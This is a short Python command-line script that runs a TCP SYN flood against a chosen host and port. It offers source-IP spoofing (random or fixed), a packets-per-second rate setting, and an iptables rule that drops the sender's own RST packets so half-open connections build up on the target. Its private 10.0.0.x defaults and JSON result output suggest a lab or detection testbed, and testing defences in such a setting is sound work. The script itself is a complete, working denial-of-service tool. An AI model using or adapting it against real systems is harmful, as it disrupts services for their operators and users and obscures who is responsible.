#!/usr/bin/env python3
"""TCP SYN flood: bare SYNs, handshake never completed."""
import argparse
import json
import random
import subprocess
import sys

import raw

HOSTS = ("10.0.0.1", "10.0.0.2", "10.0.0.66", "10.0.0.100")


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--target", default="10.0.0.100")
    p.add_argument("--dport", type=int, default=80)
    p.add_argument("--src", default="10.0.0.66")
    p.add_argument("--spoof", default="none", help="none | random | fixed IP")
    p.add_argument("--pps", type=int, default=500)
    p.add_argument("--duration", type=float, default=10)
    p.add_argument("--count", type=int, default=0)
    p.add_argument("--json")
    p.add_argument("--no-rst-block", action="store_true",
                   help="do not drop our own RSTs to the target during the flood")
    a = p.parse_args()

    # With --spoof none the kernel answers the target's SYN-ACKs with RST and frees
    # its half-open slots; drop those RSTs for the run so SYN_RECV actually grows.
    rule = None
    if a.spoof == "none" and not a.no_rst_block:
        rule = ["OUTPUT", "-p", "tcp", "--tcp-flags", "RST", "RST", "-d", a.target, "-j", "DROP"]
        try:
            subprocess.run(["iptables", "-I"] + rule, check=True, capture_output=True)
        except (OSError, subprocess.CalledProcessError) as e:
            print("warning: no iptables RST-drop rule (%s); SYN_RECV will stay low" % e, file=sys.stderr)
            rule = None

    def make(i):
        src = a.src if a.spoof == "none" else (raw.random_ip(exclude=HOSTS) if a.spoof == "random" else a.spoof)
        return raw.tcp_packet(src, a.target, random.randint(1024, 65535), a.dport, raw.SYN)

    try:
        res = raw.send_loop(make, a.target, a.pps, a.duration, a.count)
    finally:
        if rule:
            subprocess.run(["iptables", "-D"] + rule, capture_output=True)

    res.update(attack="synflood", target=a.target, dport=a.dport, spoof=a.spoof, pps=a.pps)
    if a.json:
        with open(a.json, "w") as f:
            json.dump(res, f)


if __name__ == "__main__":
    main()
